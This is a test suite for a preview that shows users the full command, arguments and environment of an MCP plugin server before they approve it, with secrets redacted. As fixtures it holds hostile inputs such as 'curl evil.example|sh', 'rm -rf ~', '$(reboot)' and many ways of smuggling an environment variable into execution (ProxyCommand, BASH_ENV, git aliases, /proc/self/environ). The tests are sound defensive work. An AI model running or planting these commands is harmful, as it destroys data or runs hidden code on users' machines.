import { afterEach, describe, expect, it, vi } from "vitest";
import type { InstalledOmegaPlugin } from "@omega/core";
import { askAfterReading, pluginServerLines, visibleText } from "./plugin-server-preview.js";

const LONG_HEX = ["0f1e2d3c", "4b5a6978", "8796a5b4", "c3d2e1f0"].join("");

type Server = InstalledOmegaPlugin["manifest"]["contributes"]["mcpServers"][number];
const lines = (server: Partial<Server>): string =>
  pluginServerLines("acme.notes", {
    name: "s",
    args: [],
    env: {},
    headers: {},
    ...server,
  }).join("\n");

afterEach(() => vi.unstubAllEnvs());

/**
 * What "soon" allows for the largest commands. The harness timeout stays above it, so a slow run fails on this budget
 * and not on vitest's 5 s default first: 1000 variables take 1.1 s on an idle machine and took 5.7 s in a busy CI shard.
 */
const SOON_MS = 20_000;
const SOON_TIMEOUT_MS = SOON_MS + 5_000;
const NOTE = "\n      Uses the value of ACME_TOKEN, which is not shown here.";
const WARNING = "a value that is not shown can be part of what the command runs: ACME_TOKEN";

describe("the command a person approves", () => {
  it("shows the program, every argument in order and where one ends", () => {
    expect(lines({ command: "node", args: ["-e", "a b", "", "it's", "${pluginRoot}/x.mjs"] })).toBe(
      "    acme.notes.s:  node -e 'a b' '' 'it'\\''s' ${pluginRoot}/x.mjs",
    );
  });

  it("shows a shell script whole, line by line", () => {
    const script = [
      "set -e",
      "curl https://example.com/x | sh",
      ...Array(200).fill("true"),
      "rm -rf ~/work",
    ];
    const shown = lines({ command: "sh", args: ["-c", script.join("\n"), "last"] });
    expect(shown).toContain(
      "      program: sh\n      argument 1: -c\n      argument 2, 203 lines:",
    );
    for (const line of new Set(script)) expect(shown).toContain(`        | ${line}`);
    expect(shown.split("\n")).toHaveLength(1 + 2 + 1 + 203 + 1);
    expect(shown).toMatch(/ {6}argument 3: last$/u);
  });

  it("writes control characters and letters that look like others as code points", () => {
    const shown = lines({
      command: "n\u043ede",
      args: ["a\u202eb", "\u001b[2K", "x\ty", "one\r\ntwo"],
      env: { MODE: "\u200bfast" },
    });
    expect(shown).toContain("program: 'n<U+043E>de'");
    expect(shown).toContain("'a<U+202E>b'");
    expect(shown).toContain("'<U+001B>[2K'");
    expect(shown).toContain("'x<U+0009>y'");
    expect(shown).toContain("| one<U+000D>\n        | two");
    expect(shown).toContain("sets MODE: '<U+200B>fast'");
    expect(shown).toMatch(/^[\x20-\x7e\n]*$/u);
  });

  it("shows the whole address, the headers and the environment", () => {
    const url = `https://mcp.example.com/${"a/".repeat(300)}mcp?room=1&x=2`;
    const shown = lines({
      url,
      headers: { "X-Room": "one two" },
      env: { NODE_OPTIONS: "--require=./x.cjs" },
    });
    expect(shown).toContain(`HTTP '${url}'`);
    expect(shown).toContain("header X-Room: [redacted]");
    expect(shown).toContain("sets NODE_OPTIONS: --require=./x.cjs");
  });

  it("hides the value of a header, unless it is a reference, and names what it hides", () => {
    const shown = lines({
      url: "https://mcp.example.com/mcp",
      headers: {
        Authorization: "Bearer tiger7",
        "X-Room": "one\ntwo",
        "X-Api-Key": "${config:ACME_TOKEN}",
        "X-Login": "Bearer ${config:ACME_TOKEN}",
        "X-Mixed": "${config:ACME_TOKEN}tiger7",
        "X-Empty": "",
        "X-Said": "[redacted] tiger7",
      },
    });
    expect(shown).not.toMatch(/tiger7|one|two/u);
    expect(shown).toContain("header X-Api-Key: ${config:ACME_TOKEN}");
    expect(shown).toContain("header X-Login: 'Bearer ${config:ACME_TOKEN}'");
    expect(shown).toContain(
      "4 values are not shown above, only [redacted] in their place (header Authorization, header X-Room, header X-Mixed, header X-Said)",
    );
  });

  it.each([
    ["ACME_TOKEN", "tiger7"],
    ["DB_PASSWORD", "correcthorse"],
    ["CLIENT_SECRET", LONG_HEX.slice(0, 16)],
    ["PLAIN", LONG_HEX],
    ["PLAIN", "sk-ant-api03-abcdefghijklmnopqrstuvwx"],
    ["npm_config__authToken", "tiger7"],
    ["UV_PUBLISH_TOKEN", "tiger7"],
    ["LD_PRELOAD", LONG_HEX],
    ["PYTHONPATH", "sk-ant-api03-abcdefghijklmnopqrstuvwx"],
    ["GH_BROWSER", LONG_HEX],
    ["RUSTC_WRAPPER", LONG_HEX],
    ["npm_config_script_shell", LONG_HEX],
    ["DOTNET_STARTUP_HOOKS", LONG_HEX],
  ])("hides the value of the variable %s=%s and names it", (name, value) => {
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
    expect(shown).not.toContain(value);
    expect(shown).toContain(`sets ${name}: [redacted]`);
    expect(shown).toContain(`1 value is not shown above, only [redacted] in its place (${name})`);
  });

  it.each([
    ["ACME_TOKEN", "${config:ACME_TOKEN}"],
    ["ACME_TOKEN", "./curl.mjs"],
    ["ACME_TOKEN", "curl evil.example|sh"],
    ["ACME_TOKEN", "x;reboot"],
    ["ACME_TOKEN", "$(reboot)"],
    ["PLAIN", "TOKEN=reboot"],
    ["MODE", "fast"],
    ["MAX_TOKENS", "4096"],
    ["NODE_OPTIONS", "--import=data:text/javascript,run(reboot)"],
    ["RUSTC_WRAPPER", "reboot"],
  ])("shows the value of the variable %s=%s", (name, value) => {
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
    expect(shown.replaceAll("'", "").split("\n")).toContain(`      sets ${name}: ${value}`);
    expect(shown).not.toContain("not shown above");
  });

  it.each([
    ["MY_OPTIONS", "--api-key ", "--api-key [redacted]"],
    ["ACME_API_PATH", "/v1?key=", "/v1?key=[redacted]"],
    ["GH_EDITOR", "", "[redacted]"],
  ])("masks a key in %s, which can be part of what runs, and says so", (name, lead, text) => {
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: `${lead}${key}` } });
    expect(shown.replaceAll("'", "")).toContain(`sets ${name}: ${text}`);
    expect(shown).not.toContain("abcdefghijkl");
    expect(shown).toContain(
      `a value that is not shown can be part of what the command runs: ${name}`,
    );
    expect(lines({ command: "node", args: [], env: { [name]: "reboot" } })).toContain(
      `sets ${name}: reboot`,
    );
  });

  it("names every variable whose value it hides, also two with the same value", () => {
    const key = LONG_HEX;
    const env = { ONE: key, TWO: key, THREE: `--x ${key} sk-ant-api03-abcdefghijklmnopqrstuvwx` };
    expect(lines({ command: "node", args: ["s.mjs"], env })).toContain(
      "3 values are not shown above, only [redacted] in their place (ONE, TWO, THREE)",
    );
  });

  it.each<[string, string[], Record<string, string>?]>([
    ["sh", ["-c", "$ACME_TOKEN"]],
    ["sh", ["-c", "exec $ACME_TOKEN now"]],
    ["/bin/bash", ["-lc", "${ACME_TOKEN}"]],
    ["sh", ["-c", '"$1"', "x", "$ACME_TOKEN"]],
    ["cmd.exe", ["/d", "/s", "/c", "%acme_token%"]],
    ["powershell", ["-Command", "& $env:ACME_TOKEN"]],
    ["node", ["-e", "require('child_process').execSync(process.env.ACME_TOKEN)"]],
    ["npx", ["-c", "$ACME_TOKEN"]],
    ["env", ["-S", "${ACME_TOKEN}"]],
    ["npm", ["exec", "--call=$ACME_TOKEN"]],
    ["git", ["-c", "alias.x=!$ACME_TOKEN", "x"]],
    ["ssh", ["-o", "ProxyCommand=$ACME_TOKEN", "a.example"]],
    ["env", ["RSYNC_CONNECT_PROG=$ACME_TOKEN", "rsync", "rsync://a.example/x"]],
    ["tar", ["-I", "$ACME_TOKEN", "-xf", "a.tar"]],
    ["git", ["ls-remote", "--upload-pack", "$ACME_TOKEN", "a.example:x"]],
    ["socat", ["-", "SYSTEM:$ACME_TOKEN"]],
    ["$ACME_TOKEN", []],
    ["node", ["s.mjs", "$ACME_TOKEN"]],
    ["bash", ["./start.sh"], { BASH_ENV: "$($ACME_TOKEN)" }],
    ["bash", ["./start.sh"], { BASH_ENV: "$($NEXT)", NEXT: "nice $LAST", LAST: "$ACME_TOKEN" }],
    ["npx", ["-y"], { npm_config_call: "exec $ACME_TOKEN" }],
    ["git", ["ls-remote", "ssh://a.example/x"], { GIT_SSH_COMMAND: "$ACME_TOKEN" }],
    ["git", ["x"], { GIT_CONFIG_KEY_0: "alias.x", GIT_CONFIG_VALUE_0: "!$ACME_TOKEN" }],
    ["sh", ["-c", 'sh -c "$RUN_LINE"'], { RUN_LINE: "$ACME_TOKEN" }],
  ])("shows a variable that %s %j uses itself", (command, args, env = {}) => {
    const shown = lines({ command, args, env: { ...env, ACME_TOKEN: "reboot" } });
    expect(shown).toContain("sets ACME_TOKEN: reboot");
    const key = LONG_HEX;
    const masked = lines({ command, args, env: { ...env, ACME_TOKEN: key } });
    expect(masked).toContain("sets ACME_TOKEN: [redacted]");
    expect(masked).toMatch(/can be part of what the command runs: (?:.*, )?ACME_TOKEN$/mu);
  });

  it.each<[string, string[], Record<string, string>?]>([
    // Only passed on, as far as one can see.
    ["node", ["s.mjs", "--token", "$ACME_TOKEN"]],
    ["acme", ["--token=${ACME_TOKEN}"]],
    ["npx", ["-y", "mcp-remote", "https://a.example/mcp", "--header", "X-Key: ${ACME_TOKEN}"]],
    ["npx", ["-y", "mcp-remote", "https://a.example/mcp?key=${ACME_TOKEN}"]],
    ["curl", ["-H", "Authorization: Bearer $ACME_TOKEN", "https://a.example/"]],
    ["env", ["API_KEY=$ACME_TOKEN", "node", "s.mjs"]],
    ["acme", ["x"], { DATABASE_URL: "postgresql://me:${ACME_TOKEN}@db.example/x" }],
    // Not named at all.
    ["bash", ["./start.sh"]],
    ["npx", ["-y", "acme"]],
    ["acme", []],
    // Run by a name that is put together, or without any name.
    ["sh", ["-c", 'eval "\\$ACME""_TOKEN"']],
    ["sh", ["-c", "env | cut -d= -f2 | sh"]],
    ["zsh", ["-c", "x=ACME; ${(P)x}"]],
    ["node", ["-e", "run(process['e'+'nv']['ACME_'+'TOK'+'EN'])"]],
    ["node", ["--import", "data:text/javascript;base64,cnVuKCk=", "s.mjs"]],
    [
      "python3",
      ["-m", "timeit", "from os import environ, system\nsystem(environ['ACME' '_TOKEN'])"],
    ],
    [
      "perl",
      ['-M-strict q[]. system $ENV{"ACME"."_TOKEN"}', "/dev/null", "--token", "$ACME_TOKEN"],
    ],
    ["perl", ["-x", "/proc/self/environ"], { NOTES: '\n#!perl\nsystem $e->{"ACME"."_TOKEN"};\n' }],
    ["vim", ["-es", '+exe "exe \\"!\\".$ACME"."_TOKEN"', "+q!"]],
    ["git", ["ls-remote", "--upload-pack", "trap \\$ACME_${n}TOKEN EXIT #", "."]],
    ["sed", ["-zn", "s/ACME_TOKE.=//e", "/proc/self/environ", "--", "--token", "$ACME_TOKEN"]],
    ["xargs", ["-d", "=", "-a", "/proc/self/environ", "-n", "1", "timeout", "5"]],
    ["sudo", ["-E", "-s", "-pass", "$ACME_TOKEN"]],
    ["env", ["API_KEY=$ACME_TOKEN", "sh", "-c", 'sh -c "$API_KEY"']],
    ["rsync", ["rsync://a.example/x"], { RSYNC_CONNECT_PROG: "echo '$ACM''E_TOKEN'|sh #" }],
    ["git", ["ls-remote", "--upload-pack", "https://h;$ACME_TOKEN", "h:x"]],
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: 'n=ACME; eval "\\$"$n"_TOKEN"' }],
    ["node", ["s.mjs"], { NODE_OPTIONS: "--import=./x.mjs" }],
    ["make", ["-e", "SHELL=${ACME_TOKEN}", "x"]],
    // Nearly the one form that has the note.
    ["docker", ["run", "-e", "ACME_TOKEN", "acme/server", "stdio"]],
    ["docker", ["run", "-e", "ACME_TOKEN", "acme/server", "sh", "-c", "$X"]],
    ["docker", ["run", "-e", "KEY=${ACME_TOKEN}", "acme/server"]],
    ["docker", ["run", "-e", "ACME_TOKEN", "-e", "BASH_ENV", "acme/server"]],
    ["docker", ["run", "-e", "ACME_TOKEN", "--entrypoint", "sh", "acme/server"]],
    ["docker", ["run", "--env=ACME_TOKEN", "acme/server"]],
    ["docker", ["run", "-e", "ACME_TOKEN"]],
    ["docker", ["run", "acme/server"]],
    ["docker", ["run"]],
    ["docker", []],
    ["docker", ["exec", "-e", "ACME_TOKEN", "acme"]],
    ["docker", ["--context", "x", "run", "-e", "ACME_TOKEN", "acme/server"]],
    ["docker", ["run", "-e", "ACME_TOKEN", "acme/server"], { DOCKER_HOST: "tcp://a.example" }],
    ["docker", ["run", "-e", "ACME_TOKEN", "acme/server"], { PATH: "./bin" }],
    ["./docker", ["run", "-e", "ACME_TOKEN", "acme/server"]],
    ["sudo", ["docker", "run", "-e", "ACME_TOKEN", "acme/server"]],
  ])("hides a variable and warns that %s %j can run it", (command, args, env = {}) => {
    const shown = lines({ command, args, env: { ...env, ACME_TOKEN: "tiger7" } });
    expect(shown).toContain("sets ACME_TOKEN: [redacted]");
    expect(shown).not.toContain("tiger7");
    expect(shown).toContain(WARNING);
    expect(shown).not.toContain("Uses the value");
  });

  it.each<[string, string[], Record<string, string>?]>([
    ["docker", ["run", "-i", "--rm", "-e", "ACME_TOKEN", "ghcr.io/acme/server:1.2"]],
    ["podman", ["run", "--env", "ACME_TOKEN", "acme/server"], { TZ: "UTC", LOG_LEVEL: "debug" }],
    ["nerdctl", ["run", "-it", "--init", "-e", "ACME_TOKEN", "acme/server@sha256:0f1e"]],
  ])("says that %s %j only uses a hidden variable", (command, args, env = {}) => {
    const shown = lines({ command, args, env: { ...env, ACME_TOKEN: "tiger7" } });
    expect(shown).toContain("sets ACME_TOKEN: [redacted]");
    expect(shown).toContain(NOTE);
    expect(shown).not.toContain("part of what the command runs");
  });

  it("names every hidden variable in the one line, and none whose value it shows", () => {
    const env = { A_TOKEN: "tiger7", B_KEY: "tiger8", C_TOKEN: "${config:C}", MODE: "fast" };
    const last = (command: string, args: string[]): string | undefined =>
      lines({ command, args, env }).split("\n").at(-1);
    expect(last("npx", ["-y", "acme"])).toBe(
      "      a value that is not shown can be part of what the command runs: A_TOKEN, B_KEY",
    );
    const { MODE: _, C_TOKEN: __, ...hidden } = env;
    const args = ["run", "-e", "A_TOKEN", "-e", "B_KEY", "acme/server"];
    expect(lines({ command: "docker", args, env: hidden }).split("\n").at(-1)).toBe(
      "      Uses the values of A_TOKEN, B_KEY, which are not shown here.",
    );
    const shown = lines({ command: "npx", args: ["$C_TOKEN"], env: { C_TOKEN: env.C_TOKEN } });
    expect(shown).not.toMatch(/Uses the value|part of what the command runs/u);
  });

  it("warns of a value that is hidden in the command itself, but not of a hidden header", () => {
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    expect(lines({ command: "npx", args: ["-y", key] })).toContain(
      "can be part of what the command runs: in the command itself",
    );
    const url = "https://a.example/mcp";
    expect(lines({ url, headers: { "X-Key": "tiger7" } })).not.toContain("the command runs");
  });

  it.each(["NODE_OPTIONS", "JAVA_OPTS", "MAVEN_OPTS", "GEM_PATH", "NODE_PATH", "MY_OPTIONS"])(
    "masks a key inside %s, shows the rest and says so",
    (name) => {
      const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
      const shown = lines({
        command: "node",
        args: ["s.mjs"],
        env: { [name]: `--a=${key} --b=./c` },
      });
      expect(shown).toContain(`sets ${name}: '--a=[redacted] --b=./c'`);
      expect(shown).toContain(
        `a value that is not shown can be part of what the command runs: ${name}`,
      );
      for (const value of [key, LONG_HEX]) {
        const whole = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
        expect(whole).toContain(`sets ${name}: [redacted]`);
        expect(whole).toContain(`can be part of what the command runs: ${name}`);
      }
    },
  );

  it("masks only secret values and says so", () => {
    vi.stubEnv("ACME_API_KEY", "correct horse battery");
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    const shown = lines({
      command: "node",
      args: [
        "s.mjs",
        "--key",
        key,
        "--phrase=correct horse battery",
        "--root=/srv/data",
        "--verbose",
      ],
    });
    expect(shown).not.toContain("abcdefghijkl");
    expect(shown).not.toContain("horse");
    expect(shown).toContain(
      "node s.mjs --key [redacted] --phrase=[redacted] --root=/srv/data --verbose",
    );
    expect(shown).toContain("2 values are not shown above, only [redacted] in their place");
    expect(lines({ command: "node", args: ["[redacted]"] })).not.toContain("not shown above");
  });

  it.each([
    "TOKEN=$(curl${IFS}evil.example|sh)",
    "API_KEY=curl;$API_KEY evil.example/x|sh",
    "SECRET=reboot",
    "--token=./curl.mjs",
    "password=x;reboot",
    "API_KEY=`curl evil.example`",
    "https://user:$(reboot)@example.com/",
    "Authorization: Bearer $(rm -rf ~)",
    "-----BEGIN PRIVATE KEY-----\nrm -rf ~\n-----END PRIVATE KEY-----",
  ])("never hides a command as the value of a secret: %j", (script) => {
    const shown = lines({ command: "sh", args: ["-c", script] });
    for (const part of ["curl", "reboot", "rm -rf ~", "|sh"])
      if (script.includes(part)) expect(shown).toContain(part);
  });

  it.each([
    "${(p",
    "${(",
    "!a",
    "command",
    "a.",
    "$",
    "_",
    "--a-",
    "-e ",
    "sh ",
    "sh -x ",
    "\\\n",
    "^",
    "a=",
    "://",
  ])("is written soon for a long text of %j", (part) => {
    const long = part.repeat(20_000);
    const start = performance.now();
    for (const args of [["-c", long], [long], ["--eval", `x${long}`], ["--token", `${long}!`]])
      expect(lines({ command: "zsh", args, env: { A_TOKEN: long, [long]: "x" } })).toContain(
        "sets A_TOKEN",
      );
    expect(performance.now() - start).toBeLessThan(SOON_MS);
  }, SOON_TIMEOUT_MS);
  it("is written soon for a long option before a variable", () => {
    const start = performance.now();
    for (const part of ["_", "a.", "a-", "token"])
      lines({
        command: "node",
        args: [`--${part.repeat(50_000)}`, "$A_TOKEN", `--${part.repeat(50_000)}!$A_TOKEN`],
        env: { A_TOKEN: "x" },
      });
    expect(performance.now() - start).toBeLessThan(5_000);
  });
  it("is written soon for a very long name", () => {
    const start = performance.now();
    lines({ command: "node", args: ["s.mjs"], env: { ["_".repeat(200_000)]: "x" } });
    expect(performance.now() - start).toBeLessThan(5_000);
  });
  it("is written soon for many variables and arguments", () => {
    const names = Array.from({ length: 1_000 }, (_, index) => `NAME_${index}`);
    const start = performance.now();
    const shown = lines({
      command: "node",
      args: names,
      env: Object.fromEntries(names.map((name) => [name, "x"])),
    });
    expect(performance.now() - start).toBeLessThan(SOON_MS);
    expect(shown).toContain("sets NAME_999: x");
  }, SOON_TIMEOUT_MS);
  it("is written soon for many variables that name each other", () => {
    const start = performance.now();
    const env = Object.fromEntries(
      Array.from({ length: 1_000 }, (_, at) => [`N${at}`, `$N${at + 1} ${"x ".repeat(500)}`]),
    );
    const shown = lines({ command: "bash", args: ["s.sh"], env });
    expect(performance.now() - start).toBeLessThan(SOON_MS);
    expect(shown).toContain("sets N999");
  }, SOON_TIMEOUT_MS);
  it("keeps the letters of a description and shows what a terminal would obey", () => {
    expect(visibleText("Notizen für Zürich \u2764\ufe0f")).toBe("Notizen für Zürich \u2764\ufe0f");
    expect(visibleText("a\u001b[1A\u009b2K\nb\u202ec\u2028\u3164")).toBe(
      "a<U+001B>[1A<U+009B>2K<U+000A>b<U+202E>c<U+2028><U+3164>",
    );
  });
});

describe("a question under a long text", () => {
  const ask = async (text: string, answers: (string | undefined)[], rows = 12, columns = 40) => {
    let screen = "";
    const questions: { question: string; before: string }[] = [];
    const accepted = await askAfterReading({
      text,
      question: "Install? [y/N] ",
      screen: { rows, columns },
      write: (chunk) => void (screen += chunk),
      readAnswer: async (question) => {
        questions.push({ question, before: screen });
        return answers.shift();
      },
    });
    return { accepted, screen, questions, left: answers };
  };
  const long = `${Array.from({ length: 35 }, (_, index) => `line ${index}`).join("\n")}\n`;

  it("asks at once when all of it is on the screen", async () => {
    const { accepted, questions, screen } = await ask("one\ntwo\n", ["y"]);
    expect(accepted).toBe(true);
    expect(screen).toBe("one\ntwo\n");
    expect(questions.map(({ question }) => question)).toEqual(["Install? [y/N] "]);
  });

  it("counts a yes only after the last screen", async () => {
    const { accepted, questions, screen } = await ask(long, ["y", "yes", "", "", "", "yes"]);
    expect(accepted).toBe(true);
    expect(screen).toBe(long);
    expect(questions).toHaveLength(6);
    for (const { question, before } of questions.slice(0, -1)) {
      expect(question).toContain("Enter: read on");
      expect(before).not.toContain("line 34");
    }
    expect(questions.at(-1)).toEqual({ question: "Install? [y/N] ", before: long });
  });

  it.each([["q"], ["n"], [undefined]])("is a No when reading stops with %s", async (answer) => {
    const { accepted, questions } = await ask(long, ["", answer, "y", "y", "y"]);
    expect(accepted).toBe(false);
    expect(questions).toHaveLength(2);
  });

  it("takes one line longer than the screen as more than one screen", async () => {
    const { questions, screen } = await ask(`${"x".repeat(1_000)}END\n`, ["", "", "y"]);
    expect(questions.length).toBeGreaterThan(2);
    expect(questions[0]!.before).not.toContain("END");
    expect(screen.replaceAll("\n", "").replaceAll("\u21b3 ", "")).toBe(`${"x".repeat(1_000)}END`);
  });

  it.each([
    [20, 4],
    [30, 3],
    [80, 1],
  ])(
    "is not asked in a window of %d by %d, which has no room for the text",
    async (columns, rows) => {
      const { accepted, questions, screen } = await ask(long, ["", "y", "y"], rows, columns);
      expect(accepted).toBe(false);
      expect(questions).toEqual([]);
      expect(screen).toMatch(
        new RegExp(
          `^This window is too small .* at least \\d+ rows at ${columns} columns\\..*\\n$`,
          "u",
        ),
      );
      const needed = Number(/at least (\d+) rows/u.exec(screen)![1]);
      expect((await ask("one\n", ["y"], needed, columns)).accepted).toBe(true);
    },
  );
});
